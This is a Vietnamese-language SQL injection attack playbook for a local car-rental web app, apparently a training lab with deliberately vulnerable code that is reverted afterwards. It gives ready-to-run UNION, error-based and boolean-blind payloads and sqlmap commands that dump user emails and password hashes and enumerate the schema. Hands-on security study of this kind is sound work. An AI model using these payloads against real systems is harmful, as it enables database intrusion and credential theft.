# 🎭 Các kịch bản tấn công SQL Injection

Tập hợp các **kịch bản tấn công hoàn chỉnh** (attack playbook) trên dự án local.
Mỗi kịch bản là một mục tiêu cụ thể của kẻ tấn công, kèm các bước chạy ngay được
và kết quả quan sát. Chi tiết cơ chế xem [SQLI-THUCNGHIEM-CHITIET.md](SQLI-THUCNGHIEM-CHITIET.md).

> ⚠️ Chỉ chạy trên local (`npm run dev`, http://localhost:8080). Hoàn tác sau khi xong.
> Mỗi payload có 2 dạng: **(A) dán vào thanh địa chỉ trình duyệt** và **(B) curl**.
> Lưu ý `-- -` ở cuối (comment MySQL + dấu cách bắt buộc).

Tài khoản/dữ liệu mục tiêu trong DB: 5 user (email `*@gmail.com`), mật khẩu lưu
dạng bcrypt hash.

---

## KB1 — Đánh cắp toàn bộ email + mật khẩu (UNION, `/cars`)

| | |
|---|---|
| **Mục tiêu** | Lấy username (email) + password hash của mọi người dùng |
| **Lỗ hổng** | `getAllCars` — tham số `brand` ghép thẳng vào SQL |
| **Kiểu** | UNION-based |
| **Mức độ** | 🔴 Nghiêm trọng (lộ toàn bộ credential) |

**Bước 1 — phát hiện:**
```
http://localhost:8080/cars?brand='
```
→ HTTP 500 (SQL vỡ) ⇒ có lỗ hổng.

**Bước 2 — đếm cột:** `' ORDER BY 10 -- -` (OK) rồi `' ORDER BY 11 -- -` (lỗi) ⇒ 10 cột.

**Bước 3 — khai thác (A trình duyệt):**
```
http://localhost:8080/cars?brand=' UNION SELECT 1,username,3,'x','x',6,password,8,'x','x' FROM users -- -
```
**(B curl):**
```bash
curl -s -G "http://localhost:8080/cars" \
  --data-urlencode "brand=' UNION SELECT 1,username,3,'x','x',6,password,8,'x','x' FROM users -- -"
```
**Kết quả:** mỗi user hiện thành 1 "chiếc xe": tên = email, hãng = `$2b$10$...`.

---

## KB2 — Do thám hệ thống (Error-based, `/car/:id`)

| | |
|---|---|
| **Mục tiêu** | Biết phiên bản MySQL + tên database để chuẩn bị tấn công sâu |
| **Lỗ hổng** | `getCarById` — `id` ghép thẳng; controller trả nguyên văn lỗi DB |
| **Kiểu** | Error-based |
| **Mức độ** | 🟠 Thu thập thông tin |

**Bước 1 — phát hiện:** `http://localhost:8080/car/17'` → "DB error: ... syntax ...".

**Bước 2 — khai thác:**
```
http://localhost:8080/car/17 AND updatexml(1,concat(0x7e,version(),0x3a,database()),1)
```
```bash
curl -s "http://localhost:8080/car/17%20AND%20updatexml(1,concat(0x7e,version(),0x3a,database()),1)"
```
**Kết quả:** `XPATH syntax error: '~8.0.43:rentacar'`.

---

## KB3 — Trích mật khẩu admin đầy đủ (Error-based + SUBSTRING)

| | |
|---|---|
| **Mục tiêu** | Lấy trọn chuỗi hash 60 ký tự của `admin@gmail.com` (vượt giới hạn 32 ký tự) |
| **Lỗ hổng** | `getCarById` |
| **Kiểu** | Error-based |
| **Mức độ** | 🔴 Nghiêm trọng |

`admin@gmail.com` ở dạng hex = `0x61646d696e40676d61696c2e636f6d`.

**Mảnh 1 (ký tự 1–32):**
```
http://localhost:8080/car/17 AND extractValue(1,concat(0x7e,SUBSTRING((SELECT password FROM users WHERE username=0x61646d696e40676d61696c2e636f6d),1,32)))
```
**Mảnh 2 (ký tự 33–60):**
```
http://localhost:8080/car/17 AND extractValue(1,concat(0x7e,SUBSTRING((SELECT password FROM users WHERE username=0x61646d696e40676d61696c2e636f6d),33,32)))
```
**Kết quả:** ghép 2 mảnh `~...` lại được hash đầy đủ `$2b$10$efade2...`.

---

## KB4 — Tấn công endpoint KHÔNG cần đăng nhập (`/handle-view-user/:id`)

| | |
|---|---|
| **Mục tiêu** | Lấy hash admin mà không cần tài khoản nào (endpoint mở) |
| **Lỗ hổng** | `getUserbyID` — `id` ghép thẳng; endpoint ngoài `/admin` nên không bị `isAdmin` chặn |
| **Kiểu** | UNION + Error-based |
| **Mức độ** | 🔴 Nghiêm trọng (khai thác được bởi người lạ) |

**UNION (A trình duyệt):**
```
http://localhost:8080/handle-view-user/-1 UNION SELECT 1,username,password,password,password,password,1,'x',1 FROM users WHERE username='admin@gmail.com' -- -
```
→ Hash admin hiện trong ô fullname/address/phone của form chi tiết user.

**Error-based — đếm số user:**
```
http://localhost:8080/handle-view-user/1 AND extractValue(1,concat(0x7e,(SELECT COUNT(*) FROM users)))
```
→ `XPATH syntax error: '~5'`.

---

## KB5 — Lập bản đồ toàn bộ database (UNION + information_schema)

| | |
|---|---|
| **Mục tiêu** | Liệt kê mọi bảng và cột để tìm dữ liệu giá trị |
| **Lỗ hổng** | `getAllCars` (`brand`) |
| **Kiểu** | UNION-based |
| **Mức độ** | 🟠 Do thám cấu trúc |

**Liệt kê bảng:**
```
http://localhost:8080/cars?brand=' UNION SELECT 1,table_name,3,'x','x',6,table_schema,8,'x','x' FROM information_schema.tables WHERE table_schema=database() -- -
```
→ `users, cars, rentals, session, roles, cartool, carts, …`

**Liệt kê cột bảng `users`:**
```
http://localhost:8080/cars?brand=' UNION SELECT 1,column_name,3,'x','x',6,'users',8,'x','x' FROM information_schema.columns WHERE table_name='users' -- -
```
→ `id, username, password, fullname, address, phone, accountType, avatar, roleId`

---

## KB6 — Suy luận dữ liệu kiểu đúng/sai (Boolean-based blind, `/car/:id`)

| | |
|---|---|
| **Mục tiêu** | Trả lời câu hỏi đúng/sai về DB chỉ qua việc trang ra 200 hay 500 |
| **Lỗ hổng** | `getCarById` |
| **Kiểu** | Boolean-based (biến thể, dùng khi không có UNION/lỗi chi tiết) |
| **Mức độ** | 🟡 Chậm nhưng kín đáo |

```
http://localhost:8080/car/17 AND (SELECT COUNT(*) FROM users)>3     → 200 (có xe)  => ĐÚNG: có >3 user
http://localhost:8080/car/17 AND (SELECT COUNT(*) FROM users)>99    → 500 (không)  => SAI
```
Từ chuỗi đúng/sai, attacker dò dần từng ký tự (vd `SUBSTRING(...,1,1)='a'`).

---

## KB7 — Tự động hóa toàn bộ bằng sqlmap

| | |
|---|---|
| **Mục tiêu** | Để công cụ tự dò + dump, so sánh với làm tay |
| **Mức độ** | 🔴 Mô phỏng attacker thực tế |

```bash
# 1) dò tham số brand
sqlmap -u "http://localhost:8080/cars?brand=Toyota" -p brand --batch

# 2) liệt kê database, bảng
sqlmap -u "http://localhost:8080/cars?brand=Toyota" -p brand --batch --dbs
sqlmap -u "http://localhost:8080/cars?brand=Toyota" -p brand --batch -D rentacar --tables

# 3) dump bảng users
sqlmap -u "http://localhost:8080/cars?brand=Toyota" -p brand --batch -D rentacar -T users --dump
```

---

## Bảng tổng hợp kịch bản

| KB | Endpoint | Kiểu | Mục tiêu | Trạng thái |
|----|----------|------|----------|-----------|
| KB1 | `/cars?brand=` | UNION | Dump email + hash | ✅ đã kiểm chứng |
| KB2 | `/car/:id` | Error | version + db | ✅ đã kiểm chứng |
| KB3 | `/car/:id` | Error | Hash admin đầy đủ | ✅ đã kiểm chứng |
| KB4 | `/handle-view-user/:id` | UNION + Error | Hash admin (không cần login) | ✅ đã kiểm chứng |
| KB5 | `/cars?brand=` | UNION | Bản đồ DB | ✅ đã kiểm chứng |
| KB6 | `/car/:id` | Boolean | Suy luận đúng/sai | ✅ đã kiểm chứng |
| KB7 | `/cars` | (tự động) | sqlmap dump | ▶️ cần cài sqlmap |

---

## Hoàn tác sau khi diễn tập

```bash
# tắt server: Ctrl + C
git checkout -- src/services/car.service.ts \
                src/services/item.service.ts \
                src/controllers/client/client.controller.ts \
                src/services/user.service.ts \
                src/controllers/user.controller.ts
```
Chạy lại mọi kịch bản → tất cả phải thất bại (ORM tham số hóa chặn injection).
